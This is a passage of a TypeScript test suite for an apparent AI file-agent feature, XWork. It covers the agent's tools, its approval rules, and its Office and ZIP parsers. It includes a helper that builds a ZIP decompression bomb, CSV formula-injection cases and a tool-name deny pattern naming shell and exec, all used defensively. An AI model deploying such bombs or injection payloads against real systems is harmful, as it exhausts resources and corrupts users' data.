// XWork: its tools, its approval policy, its document writers and readers, and
// how its requests and saved conversations are shaped. Its files are the real
// access against a played server; nothing talks to Anthropic (see the E2E for
// the real stack).

import test from 'node:test'
import assert from 'node:assert/strict'
import { deflateRawSync } from 'node:zlib'
import { server, type Answer, type Sent } from './lib/server'
import { Drive } from './lib/drive'
import type { RunState, ToolContext, ToolOutcome } from '../src/services/ai/tools'
import type { TurnDeps } from '../src/services/ai/agent'
import type { AIModel, ChangePreview, Conversation, Interaction, InteractionAnswer, StreamEvent, WireMessage } from '../src/services/ai/types'
import type { WorkspaceAccess, WsDoc } from '../src/services/ai/workspace'

const { buildRequest, limitFiles, runTurn, XWORK_FILE_BUDGET } = await import('../src/services/ai/agent')
const { FilesAccess } = await import('../src/services/ai/files')
const { forStorage } = await import('../src/services/ai/stored')
const { buildFile, canReplace, versionFormat, withExtension } = await import('../src/services/ai/xwork/build')
const { markdownToDocx } = await import('../src/services/ai/xwork/docx')
const { ExtractError, docxToMarkdown, xlsxToText } = await import('../src/services/ai/xwork/extract')
const { BATCH_LIMIT, MAX_WRITES_PER_REQUEST, fingerprint, stableJson, xworkDecision } = await import('../src/services/ai/xwork/policy')
const { IMAGE_LIMIT, PDF_LIMIT, XWORK_READ_ONLY, XWORK_TOOLS, readKind, runXWorkTool } = await import('../src/services/ai/xwork/tools')
const { rowsToSheet } = await import('../src/services/ai/sheet')
const { RateGate } = await import('../src/services/gate')
const { writeZip } = await import('../src/utils/workspace/docx')
const { isDateFormat, serialToDate } = await import('../src/utils/workspace/readWorkbook')
const { buildWorkbook, isSafeFormula, rowsToCsv, sheetNames } = await import('../src/utils/workspace/writeWorkbook')
const { ZipError, readZipEntries } = await import('../src/utils/workspace/zip')

const XWORK_MODEL: AIModel = {
  id: 'anthropic/claude-haiku-5-5', provider: 'anthropic', name: 'claude-haiku-5-5', label: 'Claude Haiku 5.5', vendor: 'Anthropic',
  tools: true, vision: true, pdf: true, local: false, default: false,
}
const t = (key: string, params?: Record<string, string | number>) => (params ? `${key} ${JSON.stringify(params)}` : key)

// ── What it works with ────────────────────────────────────────────────────────

const drive = () => new Drive().folder('fin', 'Finance').file('notes', 'notes.txt', 'hello')

interface Options { access?: Partial<Conversation['access']>; run?: RunState; docs?: WsDoc[]; meddle?: (r: Sent) => Answer | undefined }

function context(answers: InteractionAnswer[], on = drive(), { access, run = { autoApprove: false }, docs = [], meddle }: Options = {}) {
  server((r) => { const own = meddle?.(r); return own === undefined ? on.answer(r) : own })
  const files = new FilesAccess(() => ({ trashDays: 30, versionsKept: on.versionsKept }), new RateGate(10_000))
  const asked: Interaction[] = []
  const conv: Conversation = {
    v: 1, id: 'c', title: '', createdAt: '', updatedAt: '', modelId: XWORK_MODEL.id, mode: 'agent', agent: 'xwork', language: 'en',
    transcript: [], meta: [], tools: {}, access: { workspace: false, shareAll: false, sharedDocs: [], sharedFiles: [], ...access },
  }
  const workspace = {
    documents: docs, folderList: [], async ensure() {}, doc: (id: string) => docs.find((d) => d.id === id), folderName: () => '',
    async read(id: string) { return { doc: docs.find((d) => d.id === id), model: rowsToSheet([['Ann', '4000']]), revision: 1 } },
  } as unknown as WorkspaceAccess
  const ctx: ToolContext = {
    access: workspace, files, settings: null, conversation: conv, model: XWORK_MODEL, run, reads: new Map(),
    t: t as ToolContext['t'], signal: new AbortController().signal, policy: xworkDecision,
    ask: async (i) => { asked.push(i); return answers.shift() ?? 'deny' },
  }
  const use = (name: string, input: object): Promise<ToolOutcome> => runXWorkTool(name, input, undefined, ctx)
  /** Uploaded contents are there when it is over. */
  const does = async (name: string, input: object) => {
    const out = await use(name, input)
    assert.equal(out.status, 'done', out.content)
    await on.settled()
    return out
  }
  const shown = () => {
    const last = asked.at(-1)
    assert.ok(last?.kind === 'approve', `asked for: ${last?.kind}`)
    return last.preview as ChangePreview & { others?: object; leavesE2EE?: boolean }
  }
  return { ctx, asked, files, conv, run, on, use, does, shown }
}
const bufferOf = (on: Drive, id: string) => new Uint8Array(on.thing(id)!.content).buffer as ArrayBuffer

const enc = (s: string) => new TextEncoder().encode(s)

/** A ZIP with each entry deflated (method 8), like Office writes them. */
function deflatedZip(entries: Record<string, Uint8Array>): ArrayBuffer {
  const parts: Uint8Array[] = []
  const central: Uint8Array[] = []
  let offset = 0
  for (const [name, data] of Object.entries(entries)) {
    const nameBytes = enc(name)
    const comp = new Uint8Array(deflateRawSync(data))
    const local = new Uint8Array(30 + nameBytes.length)
    const lv = new DataView(local.buffer)
    lv.setUint32(0, 0x04034b50, true); lv.setUint16(8, 8, true)
    lv.setUint32(18, comp.length, true); lv.setUint32(22, data.length, true); lv.setUint16(26, nameBytes.length, true)
    local.set(nameBytes, 30)
    const cd = new Uint8Array(46 + nameBytes.length)
    const cv = new DataView(cd.buffer)
    cv.setUint32(0, 0x02014b50, true); cv.setUint16(10, 8, true)
    cv.setUint32(20, comp.length, true); cv.setUint32(24, data.length, true); cv.setUint16(28, nameBytes.length, true)
    cv.setUint32(42, offset, true)
    cd.set(nameBytes, 46)
    parts.push(local, comp)
    central.push(cd)
    offset += local.length + comp.length
  }
  const cdSize = central.reduce((s, c) => s + c.length, 0)
  const end = new Uint8Array(22)
  const ev = new DataView(end.buffer)
  ev.setUint32(0, 0x06054b50, true); ev.setUint16(8, central.length, true); ev.setUint16(10, central.length, true)
  ev.setUint32(12, cdSize, true); ev.setUint32(16, offset, true)
  const all = [...parts, ...central, end]
  const out = new Uint8Array(all.reduce((s, p) => s + p.length, 0))
  let at = 0
  for (const p of all) { out.set(p, at); at += p.length }
  return out.buffer
}

const W = 'xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"'

// ── The tool set ──────────────────────────────────────────────────────────────

test('XWork has its own closed tool set, within what the gateway accepts', () => {
  const names = XWORK_TOOLS.map((x) => x.name)
  for (const n of ['read_file', 'get_file_details', 'create_file', 'save_file_version', 'copy_files', 'export_document', 'list_files', 'search_files', 'move_files', 'trash_files', 'update_plan', 'list_workspace', 'create_document']) {
    assert.ok(names.includes(n), `missing ${n}`)
  }
  assert.ok(!names.some((n) => /settings|delete|empty_trash|password|vault|security|shell|exec/i.test(n)), 'no settings, nothing destructive, no raw access')
  assert.equal(new Set(names).size, names.length, 'no duplicate tool names')
  assert.ok(XWORK_TOOLS.length <= 40, 'the gateway accepts at most 40 tools')
  for (const tool of XWORK_TOOLS) {
    assert.ok(tool.description.length <= 4000, `${tool.name}: description too long for the gateway`)
    assert.ok(JSON.stringify(tool.input_schema).length < 16 * 1024, `${tool.name}: schema too large for the gateway`)
  }
  for (const n of ['read_file', 'get_file_details', 'list_files', 'search_workspace']) assert.ok(XWORK_READ_ONLY.has(n), `${n} only reads`)
  for (const n of ['create_file', 'save_file_version', 'copy_files', 'move_files', 'trash_files', 'export_document']) assert.ok(!XWORK_READ_ONLY.has(n), `${n} changes things`)
  // Descriptions say what really happens under XWork's rules.
  assert.match(XWORK_TOOLS.find((x) => x.name === 'move_files')!.description, /up to 10 files happen right away/)
  assert.match(XWORK_TOOLS.find((x) => x.name === 'trash_files')!.description, /approves it first/)
})

test('the approval policy: creations and small recoverable changes go ahead, the rest is confirmed', () => {
  const files = (n: number) => Array.from({ length: Math.min(n, 3) }, (_, i) => ({ name: `f${i}`, from: null, size: 1 }))
  const auto: ChangePreview[] = [
    { type: 'create', kind: 'docx', title: 'a', folder: null },
    { type: 'folder', name: 'x' },
    { type: 'file-folder', name: 'x', parent: null },
    { type: 'rename', doc: { id: '1', title: 'a', kind: 'document' }, before: 'a', after: 'b' },
    { type: 'file-rename', before: 'a', after: 'b' },
    { type: 'files-move', target: null, count: BATCH_LIMIT, files: files(BATCH_LIMIT) },
    { type: 'files-copy', target: null, count: 1, files: files(1) },
  ]
  const ask: ChangePreview[] = [
    { type: 'files-move', target: null, count: BATCH_LIMIT + 1, files: files(BATCH_LIMIT + 1) },
    { type: 'files-copy', target: null, count: BATCH_LIMIT + 1, files: files(BATCH_LIMIT + 1) },
    { type: 'files-trash', count: 1, totalSize: 1, days: 30, files: [{ name: 'a', folder: null, size: 1 }] },
    { type: 'replace-original', original: 'a.docx', before: 1, size: 2, folder: null },
    { type: 'edit-document', doc: { id: '1', title: 'a', kind: 'document' }, changes: [] },
    { type: 'settings', changes: [] },
  ]
  for (const p of auto) assert.equal(xworkDecision(p), 'auto', p.type)
  for (const p of ask) assert.equal(xworkDecision(p), 'ask', `${p.type} ${'count' in p ? p.count : ''}`)
})

test('the same change written twice is recognised, whatever the key order', () => {
  assert.equal(stableJson({ b: 1, a: [{ y: 2, x: 1 }] }), stableJson({ a: [{ x: 1, y: 2 }], b: 1 }))
  assert.equal(fingerprint('create_file', { name: 'a', format: 'md' }), fingerprint('create_file', { format: 'md', name: 'a' }))
  assert.notEqual(fingerprint('create_file', { name: 'a' }), fingerprint('create_file', { name: 'b' }))
})

// ── Creating files ────────────────────────────────────────────────────────────

test('create_file builds a real Word file with a table, without asking, and never twice in one request', async () => {
  const { asked, on, does } = context(['allow'])
  const input = { name: 'Q1 report', format: 'docx', folder: 'Finance', markdown: '# Q1\n\nRevenue **grew**.\n\n| Month | Amount |\n| --- | ---: |\n| Jan | 100 |\n| Feb | 120 |\n\n1. First\n2. Second' }
  const first = await does('create_file', input)
  assert.deepEqual(asked.map((a) => a.kind), ['files'], 'only consent to see Files was asked: creating needs no approval')
  assert.deepEqual(first.change, { kind: 'files-create', fileIds: ['new1'] })
  assert.equal(on.whereIs('new1'), 'Finance/Q1 report.docx')

  // The document reads back with its heading, bold text, table and numbered list.
  const md = await docxToMarkdown(bufferOf(on, 'new1'))
  assert.match(md, /^# Q1/m)
  assert.match(md, /Revenue \*\*grew\*\*\./)
  assert.match(md, /\| Month \| Amount \|\n\| --- \| --- \|\n\| Jan \| 100 \|\n\| Feb \| 120 \|/)
  assert.match(md, /1\. First\n2\. Second/)

  // The model sends the same call again: it is not repeated.
  const again = await does('create_file', input)
  assert.match(again.content, /already made in this request/)
  assert.equal(on.log.length, 1, 'uploaded once')

  // Another file of that name gets a number, and the answer says which.
  const other = await does('create_file', { ...input, markdown: '# Q1 again' })
  assert.equal(on.whereIs('new2'), 'Finance/Q1 report (2).docx')
  assert.match(other.content, /Created "Q1 report \(2\)\.docx"/)
})

test('create_file: spreadsheets, CSV and text; empty content and unknown folders are refused', async () => {
  const { on, does, use } = context([], undefined, { access: { files: true } })
  await does('create_file', { name: 'Invoices.xlsx', format: 'xlsx', sheets: [{ name: 'March', rows: [['Date', 'Client', 'Amount', 'Due'], ['2026-03-01', 'Acme', '1200.5', '=NOW()'], ['2026-03-09', 'Beta', '=10*3', '=SUM(C2:C3)']] }] })
  const text = await xlsxToText(bufferOf(on, 'new1'))
  assert.match(text, /Sheet 1: "March"/)
  assert.match(text, /\| 2 \| 2026-03-01 \| Acme \| 1200\.5 \| =NOW\(\) \|/, 'ISO dates are dates, numbers are numbers; a formula that cannot be computed here keeps no value')
  assert.match(text, /\| 3 \| 2026-03-09 \| Beta \| 30 \| 1230\.5 \|/, 'a formula that can be computed carries its value, even through other formulas')

  await does('create_file', { name: 'list', format: 'csv', rows: [['a', 'b,c'], ['=1+1', '-5', '=NOW()']] })
  assert.equal(on.textOf('new2'), '\ufeffa,"b,c"\r\n2,-5,\'=NOW()\r\n', 'quoted, CRLF; a computable formula is its value, any other leading = cannot run as a formula')

  const empty = await use('create_file', { name: 'x', format: 'docx', markdown: '   ' })
  assert.match(empty.content, /markdown/)
  assert.equal((await use('create_file', { name: 'x', format: 'pptx', markdown: '# no slides' })).status, 'error')
  assert.equal((await use('create_file', { name: 'x', format: 'txt', text: 'hi', folder: 'Nowhere' })).status, 'error')
  assert.match((await use('create_file', { name: 'x', format: 'exe', text: 'MZ' })).content, /schema/)
  assert.equal(on.log.length, 2, 'nothing was uploaded for the refused calls')
})

test('a request stops making changes after its limit', async () => {
  const done = new Map(Array.from({ length: MAX_WRITES_PER_REQUEST }, (_, i) => [`x${i}`, 'did something']))
  const { on, use } = context([], undefined, { access: { files: true }, run: { autoApprove: false, done } })
  assert.match((await use('create_file', { name: 'one more', format: 'txt', text: 'x' })).content, /most one request may make/)
  assert.deepEqual(on.log, [])
})

// ── What others see, and what was private ─────────────────────────────────────

const PRIVATE_DOC: WsDoc = {
  id: 'd', kind: 'spreadsheet', title: 'Wages', folderId: null, status: 'draft', tags: [], starred: false, shared: false, createdAt: '', updatedAt: '', sizeBytes: 1, editMode: 'e2ee',
}

test('whatever others will see is asked, even after a yes to everything', async () => {
  const on = drive().team('mkt', 'Marketing', 'editor').file('plan', 'plan.txt', 'old', 'mkt').folder('club', 'Club', null, { shared: true }).file('given', 'given.txt', 'old', null, { shared: true })
  const c = context(Array(20).fill('approve'), on, { access: { files: true, shareAllFiles: true }, run: { autoApprove: true } })
  const says = async (tool: string, input: object, others: object | undefined) => {
    const before = c.asked.length
    await c.does(tool, input)
    if (others) assert.deepEqual(c.shown().others, others, `${tool} ${JSON.stringify(input)}`)
    assert.equal(c.asked.length - before, others ? 1 : 0, `${tool} ${JSON.stringify(input)}`)
  }
  await says('create_file', { name: 'a', format: 'txt', text: 'x' }, undefined)
  await says('create_file', { name: 'a', format: 'txt', text: 'x', folder: 'Marketing' }, { into: 'Marketing' })
  await says('create_file', { name: 'a', format: 'txt', text: 'x', folder: 'Club' }, { into: 'Club' })
  await says('copy_files', { file_ids: ['notes'], folder: 'Marketing' }, { into: 'Marketing' })
  await says('copy_files', { file_ids: ['plan'] }, undefined)
  for (const id of ['plan', 'given']) await c.does('read_file', { id })
  await says('save_file_version', { id: 'plan', markdown: 'new' }, { into: 'Marketing' })
  await says('save_file_version', { id: 'plan', markdown: 'new', replace_original: true }, { within: 'Marketing' })
  await says('save_file_version', { id: 'given', markdown: 'new', replace_original: true }, { given: true })
  assert.equal(on.textOf('plan'), 'new')
})

test('a private document becomes a file only after a yes, every time', async () => {
  const c = context(['decline', 'approve', 'approve'], undefined, { access: { files: true, workspace: true }, run: { autoApprove: true }, docs: [PRIVATE_DOC] })
  assert.equal((await c.use('export_document', { id: 'd', format: 'csv' })).status, 'declined')
  assert.deepEqual([c.shown().leavesE2EE, c.on.log], [true, []])
  await c.does('export_document', { id: 'd', format: 'csv' })
  assert.equal(c.asked.length, 2)
  assert.match(c.on.textOf('new1'), /Ann,4000/)
})

test('once private documents were shared, a new file may hold their text: that is asked', async () => {
  const ways: Options[] = [{ access: { files: true, sharedDocs: ['d'] } }, { access: { files: true, shareAll: true } }]
  for (const way of ways) {
    const c = context(['approve'], undefined, way)
    await c.does('create_file', { name: 'summary', format: 'md', markdown: 'Ann: 4000' })
    assert.equal(c.shown().leavesE2EE, true)
  }
  const attached = context(['approve'], undefined, { access: { files: true } })
  attached.conv.meta.push({ at: '', attachments: [{ name: 'Wages', size: 1, kind: 'workspace', documentId: 'd' }] })
  await attached.does('create_file', { name: 'summary', format: 'md', markdown: 'Ann: 4000' })
  assert.equal(attached.shown().leavesE2EE, true, 'also after the access was taken back')
})

test('where the person may only look, nothing is written or proposed', async () => {
  const on = drive().team('law', 'Contracts', 'viewer').file('lease', 'lease.txt', 'Rent', 'law')
  const c = context([], on, { access: { files: true, workspace: true, shareAllFiles: true }, docs: [PRIVATE_DOC] })
  await c.does('read_file', { id: 'lease' })
  for (const [tool, input] of [
    ['create_file', { name: 'x', format: 'txt', text: 'x', folder: 'Contracts' }], ['copy_files', { file_ids: ['notes'], folder: 'Contracts' }],
    ['save_file_version', { id: 'lease', markdown: 'x', replace_original: true }], ['export_document', { id: 'd', folder: 'Contracts' }],
  ] as const) assert.match((await c.use(tool, input)).content, /may only look at the team folder "Contracts"/, tool)
  assert.deepEqual([c.asked, on.log], [[], []])
})

// ── Reading files ─────────────────────────────────────────────────────────────

test('read_file pages long text, fetches it once per request, and asks to share first', async () => {
  const on = new Drive().file('notes', 'notes.txt', Array.from({ length: 3000 }, (_, i) => `Line ${i}`).join('\n'))
  let fetched = 0
  const c = context(['allow', 'allow'], on, { meddle: (r) => { fetched += Number(r.url === '/items/notes/content'); return undefined } })
  const first = await c.does('read_file', { id: 'notes', max_chars: 10_000 })
  assert.deepEqual(c.asked.map((a) => a.kind), ['files', 'share'], 'seeing Files, then sharing this file')
  assert.match(first.content, /characters 0–10000 of \d+/)
  assert.match(first.content, /call read_file with id "notes" and offset 10000/)
  const second = await c.does('read_file', { id: 'notes', offset: 10_000, max_chars: 100_000 })
  assert.match(second.content, /Line 2999/)
  assert.doesNotMatch(second.content, /More follows/)
  assert.equal(fetched, 1, 'the second part comes from this request\'s memory')
  assert.equal(c.asked.length, 2, 'not asked again')
  await c.does('read_file', { id: 'notes' })
  assert.equal(fetched, 2, 'whoever begins again gets the file as it is now')
})

test('read_file gives a PDF or an image to the model as the file itself', async () => {
  const pdf = enc('%PDF-1.7 fake invoice')
  const png = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a])
  const on = drive().file('inv', 'Invoice March.pdf', pdf, 'fin').file('pic', 'photo.png', png)
  const { ctx, asked, does } = context([], on, { access: { sharedFiles: ['inv', 'pic'] } })
  const r = await does('read_file', { id: 'inv' })
  assert.equal(asked.length, 0, 'a file the person selected is read without asking again')
  assert.deepEqual(r.attachment, { mediaType: 'application/pdf', data: Buffer.from(pdf).toString('base64'), title: 'Invoice March.pdf' })
  assert.match(r.content, /PDF is attached/)
  assert.equal((await does('read_file', { id: 'pic' })).attachment?.mediaType, 'image/png')
  assert.equal(ctx.reads.get('file:inv'), 1, 'and which of its contents that was')
})

test('read_file refuses what it cannot read, before fetching anything', async () => {
  const on = drive().file('old', 'Old.doc', 2000).file('huge', 'scan.pdf', PDF_LIMIT + 1).file('film', 'film.mp4', 9)
  let fetched = 0
  const { use } = context([], on, { access: { files: true, shareAllFiles: true }, meddle: (r) => { fetched += Number(r.url.endsWith('/content')); return undefined } })
  for (const [id, pattern] of [['old', /old binary Office format/], ['film', /not a document/], ['huge', /larger than 10 MB/]] as const) {
    const r = await use('read_file', { id })
    assert.equal(r.status, 'error', id)
    assert.match(r.content, pattern)
  }
  assert.equal(fetched, 0)
  assert.equal(readKind({ name: 'a.xlsm', mime: '' }), 'xlsx')
  assert.equal(readKind({ name: 'movie.mp4', mime: 'video/mp4' }), 'unsupported')
  assert.equal(PDF_LIMIT, 10 * 1024 * 1024)
  assert.equal(IMAGE_LIMIT, 5 * 1024 * 1024)
})

test('a file that grew since it was listed is not fetched to the end', async () => {
  const on = drive()
  let fetched = 0
  const c = context([], on, { access: { files: true, shareAllFiles: true }, meddle: (r) => { fetched += Number(r.url.endsWith('/content')); return undefined } })
  await c.files.ensure()
  on.thing('notes')!.size = PDF_LIMIT * 20
  assert.match((await c.use('read_file', { id: 'notes' })).content, /too large/)
  assert.equal(fetched, 0)
})

test('old text files are read, and what only looks like text is not', async () => {
  const on = new Drive().file('win', 'alt.txt', new Uint8Array([0x4d, 0xfc, 0x6c, 0x6c, 0x65, 0x72])).file('bin', 'data.txt', new Uint8Array([0x4d, 0, 1, 2]))
  const { does, use } = context([], on, { access: { files: true, shareAllFiles: true } })
  assert.match((await does('read_file', { id: 'win' })).content, /Müller/)
  assert.match((await use('read_file', { id: 'bin' })).content, /not text/)
})

test('a declined share is final: nothing is fetched or sent', async () => {
  let fetched = 0
  const { use } = context(['allow', 'deny'], undefined, { meddle: (r) => { fetched += Number(r.url.endsWith('/content')); return undefined } })
  const r = await use('read_file', { id: 'notes' })
  assert.equal(r.status, 'declined')
  assert.doesNotMatch(r.content, /hello/)
  assert.equal(fetched, 0)
})

// ── New versions and copies ───────────────────────────────────────────────────

test('save_file_version writes a new file next to the original and leaves it untouched', async () => {
  const on = drive().file('inv', 'Invoice March.pdf', '%PDF-1.7', 'fin')
  const { use, does } = context([], on, { access: { sharedFiles: ['inv'] } })
  assert.match((await use('save_file_version', { id: 'inv', markdown: '# Fixed' })).content, /Read "Invoice March.pdf" with read_file/)

  await does('read_file', { id: 'inv' })
  // Asked to replace it: a PDF cannot become a Word document in place.
  const r = await does('save_file_version', { id: 'inv', markdown: '# Invoice\n\nTotal: 1 250 €', replace_original: true })
  assert.equal(on.whereIs('new1'), 'Finance/Invoice March (xwork.versionSuffix).docx')
  assert.match(r.content, /did not replace the original, because it is a docx file/)
  assert.equal(on.textOf('inv'), '%PDF-1.7')
  assert.deepEqual(r.change, { kind: 'files-create', fileIds: ['new1'] })
})

test('replacing an original is confirmed, keeps the file and its history, and can be taken back', async () => {
  const old = new Uint8Array(await markdownToDocx('# Old').arrayBuffer())
  const on = drive().file('contract', 'Contract.docx', old, 'fin')
  const c = context(['decline', 'approve'], on, { access: { sharedFiles: ['contract'] } })
  const wish = { id: 'contract', markdown: '# New', replace_original: true }
  await c.does('read_file', { id: 'contract' })
  assert.equal((await c.use('save_file_version', wish)).status, 'declined')
  const preview = c.shown()
  assert.ok(preview.type === 'replace-original' && preview.before === old.length && preview.markdown === '# New')
  assert.deepEqual(on.log, [], 'declined: nothing was written')

  const yes = await c.does('save_file_version', wish)
  assert.match(await docxToMarkdown(bufferOf(on, 'contract')), /^# New/)
  assert.deepEqual([on.things.length, on.thing('contract')?.name], [3, 'Contract.docx'], 'the same file, and no other')
  assert.deepEqual(yes.change, { kind: 'file-version', fileIds: ['contract'], version: 2 })
  // It goes on from its own version without reading it again.
  c.run.done?.clear()
  c.run.autoApprove = true
  await c.files.undoVersion('contract', 2)
  assert.match(await docxToMarkdown(bufferOf(on, 'contract')), /^# Old/)
  await assert.rejects(c.files.undoVersion('contract', 2), /was changed since/, 'only while nothing newer is there')
})

test('what changed since it was read is not written over', async () => {
  const on = drive().file('contract', 'contract.txt', 'v1')
  const c = context(['approve'], on, { access: { sharedFiles: ['contract'] } })
  await c.does('read_file', { id: 'contract' })
  Object.assign(on.thing('contract')!, { content: enc('a colleague was faster'), version: 2 })
  const r = await c.use('save_file_version', { id: 'contract', markdown: 'mine', replace_original: true })
  assert.match(r.content, /was changed after you read it/)
  assert.equal(on.textOf('contract'), 'a colleague was faster')
  assert.match((await c.use('save_file_version', { id: 'contract', markdown: 'mine!', replace_original: true })).content, /Read "contract.txt" with read_file/)
})

test('a new version whose answer is lost is found again, not written twice', async () => {
  const on = drive().file('contract', 'contract.txt', 'v1')
  let lost = 0
  const c = context(['approve'], on, { access: { sharedFiles: ['contract'] }, meddle: (r) => {
    if (r.url !== '/uploads/whole' || lost++) return undefined
    on.answer(r)
    return null
  } })
  await c.does('read_file', { id: 'contract' })
  const r = await c.does('save_file_version', { id: 'contract', markdown: 'v2', replace_original: true })
  assert.deepEqual([on.textOf('contract'), on.thing('contract')?.version, r.change?.version], ['v2', 2, 2])
})

test('where no earlier contents are kept, an original is never replaced', async () => {
  const on = drive().file('contract', 'contract.txt', 'v1')
  on.versionsKept = 0
  const c = context([], on, { access: { sharedFiles: ['contract'] } })
  await c.does('read_file', { id: 'contract' })
  const r = await c.does('save_file_version', { id: 'contract', markdown: 'v2', replace_original: true })
  assert.match(r.content, /keeps no earlier versions/)
  assert.equal(on.textOf('contract'), 'v1')
})

test('copies are made by the server; more than 10 are shown first', async () => {
  const on = drive()
  for (let i = 0; i < 11; i += 1) on.file(`n${i}`, `n${i}.txt`, 'x')
  const c = context(['approve'], on, { access: { files: true } })
  const small = await c.does('copy_files', { file_ids: ['notes'], folder: 'Finance' })
  assert.equal(c.asked.length, 0)
  assert.match(small.content, /"notes\.txt" \(id new1\)/)
  assert.equal(on.whereIs('new1'), 'Finance/notes.txt')
  const big = await c.does('copy_files', { file_ids: Array.from({ length: 11 }, (_, i) => `n${i}`) })
  assert.equal(c.shown().type, 'files-copy')
  assert.match(big.content, /Copied 11 of 11/)
  assert.match(big.content, /"n0 \(2\)\.txt"/, 'a copy in the same folder gets a number')
  assert.deepEqual(on.log, ['POST /items/copy', 'POST /items/copy'])
})

// ── Document readers and writers ──────────────────────────────────────────────

test('Word reading keeps headings, lists, tables and text boxes; deleted text stays out', async () => {
  const styles = `<w:styles ${W}><w:style w:type="paragraph" w:styleId="Titre1"><w:name w:val="heading 1"/></w:style></w:styles>`
  const numbering = `<w:numbering ${W}><w:abstractNum w:abstractNumId="5"><w:lvl w:ilvl="0"><w:numFmt w:val="decimal"/></w:lvl><w:lvl w:ilvl="1"><w:numFmt w:val="bullet"/></w:lvl></w:abstractNum><w:num w:numId="3"><w:abstractNumId w:val="5"/></w:num></w:numbering>`
  const p = (inner: string, pPr = '') => `<w:p>${pPr ? `<w:pPr>${pPr}</w:pPr>` : ''}${inner}</w:p>`
  const r = (text: string, rPr = '') => `<w:r>${rPr ? `<w:rPr>${rPr}</w:rPr>` : ''}<w:t xml:space="preserve">${text}</w:t></w:r>`
  const body = [
    p(r('Résumé'), '<w:pStyle w:val="Titre1"/>'),
    p(`${r('Total due: ')}${r('1 250 €', '<w:b/>')}<w:del><w:r><w:delText>900 €</w:delText></w:r></w:del>`),
    p(r('First'), '<w:numPr><w:ilvl w:val="0"/><w:numId w:val="3"/></w:numPr>'),
    p(r('Detail'), '<w:numPr><w:ilvl w:val="1"/><w:numId w:val="3"/></w:numPr>'),
    p(r('Second'), '<w:numPr><w:ilvl w:val="0"/><w:numId w:val="3"/></w:numPr>'),
    `<w:tbl><w:tr><w:tc>${p(r('Item'))}</w:tc><w:tc>${p(r('Price | VAT'))}</w:tc></w:tr><w:tr><w:tc><w:tcPr><w:gridSpan w:val="2"/></w:tcPr>${p(r('Free'))}</w:tc></w:tr></w:tbl>`,
    p(`<w:r><mc:AlternateContent xmlns:mc="http://schemas.openxmlformats.org/markup-compatibility/2006"><mc:Choice Requires="wps"><w:drawing><wps:txbx xmlns:wps="x"><w:txbxContent>${p(r('Boxed note'))}</w:txbxContent></wps:txbx></w:drawing></mc:Choice><mc:Fallback><w:pict><w:txbxContent>${p(r('Boxed note'))}</w:txbxContent></w:pict></mc:Fallback></mc:AlternateContent></w:r>`),
  ].join('')
  const docx = writeZip([
    { name: 'word/document.xml', text: `<?xml version="1.0"?><w:document ${W}><w:body>${body}</w:body></w:document>` },
    { name: 'word/styles.xml', text: styles },
    { name: 'word/numbering.xml', text: numbering },
  ], 'application/zip')
  const md = await docxToMarkdown(await docx.arrayBuffer())
  assert.equal(md, [
    '# Résumé',
    'Total due: **1 250 €**',
    '1. First\n   - Detail\n2. Second',
    '| Item | Price \\| VAT |\n| --- | --- |\n| Free |  |',
    'Boxed note',
  ].join('\n\n'))
})

test('Excel reading: every sheet, shared strings, dates, booleans, cached formula results', async () => {
  const xml = (s: string) => `<?xml version="1.0"?>${s}`
  const ns = 'xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"'
  const xlsx = writeZip([
    { name: 'xl/workbook.xml', text: xml(`<workbook ${ns}><sheets><sheet name="Data" sheetId="1" r:id="rId1"/><sheet name="Old" sheetId="2" state="hidden" r:id="rId2"/></sheets></workbook>`) },
    { name: 'xl/_rels/workbook.xml.rels', text: xml('<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Target="worksheets/sheet1.xml"/><Relationship Id="rId2" Target="/xl/worksheets/s2.xml"/></Relationships>') },
    { name: 'xl/sharedStrings.xml', text: xml(`<sst ${ns}><si><t>Client</t></si><si><r><t>Ac</t></r><r><t>me</t></r></si></sst>`) },
    { name: 'xl/styles.xml', text: xml(`<styleSheet ${ns}><numFmts><numFmt numFmtId="164" formatCode="dd/mm/yyyy"/></numFmts><cellXfs><xf numFmtId="0"/><xf numFmtId="164"/><xf numFmtId="14"/></cellXfs></styleSheet>`) },
    { name: 'xl/worksheets/sheet1.xml', text: xml(`<worksheet ${ns}><sheetData><row r="1"><c r="A1" t="s"><v>0</v></c><c r="B1" t="inlineStr"><is><t>When</t></is></c><c r="C1" t="str"><v>Paid</v></c><c r="D1"><v>0.30000000000000004</v></c></row><row r="3"><c r="A3" t="s"><v>1</v></c><c r="B3" s="1"><v>46082</v></c><c r="C3" t="b"><v>1</v></c><c r="D3"><f>SUM(D1:D2)</f><v>42</v></c></row></sheetData></worksheet>`) },
    { name: 'xl/worksheets/s2.xml', text: xml(`<worksheet ${ns}><sheetData/></worksheet>`) },
  ], 'application/zip')
  const text = await xlsxToText(await xlsx.arrayBuffer())
  assert.match(text, /## Sheet 1: "Data" — 2 row\(s\) with data, columns A to D/)
  assert.match(text, /\| Row \| A \| B \| C \| D \|/)
  assert.match(text, /\| 1 \| Client \| When \| Paid \| 0\.3 \|/)
  assert.match(text, /\| 3 \| Acme \| 2026-03-01 \| TRUE \| 42 \|/)
  assert.match(text, /## Sheet 2: "Old" \(hidden\)\n\n\(empty\)/)
  assert.equal(serialToDate(0.5), '12:00')
  assert.equal(serialToDate(46082.25), '2026-03-01 06:00')
  assert.ok(isDateFormat(164, 'dd/mm/yyyy') && isDateFormat(14, undefined) && !isDateFormat(164, '0.00 "days"') && !isDateFormat(0, 'General'))
})

test('a ZIP that inflates past its cap is refused instead of exhausting memory', async () => {
  const bomb = deflatedZip({ 'word/document.xml': new Uint8Array(70 * 1024 * 1024) })
  assert.ok(bomb.byteLength < 200_000, 'small on disk')
  await assert.rejects(readZipEntries(bomb, () => true), (e: unknown) => e instanceof ZipError && e.code === 'too_large')
  await assert.rejects(docxToMarkdown(bomb), ExtractError)
  // A real deflated entry within limits reads fine.
  const ok = deflatedZip({ 'a.txt': enc('hello hello hello') })
  const got = await readZipEntries(ok, () => true)
  assert.equal(new TextDecoder().decode(got.get('a.txt')), 'hello hello hello')
  await assert.rejects(readZipEntries(enc('not a zip at all, clearly').buffer as ArrayBuffer, () => true), ZipError)
})

test('the workbook writer: safe formulas only, valid sheet names, typed cells, frozen bold header', async () => {
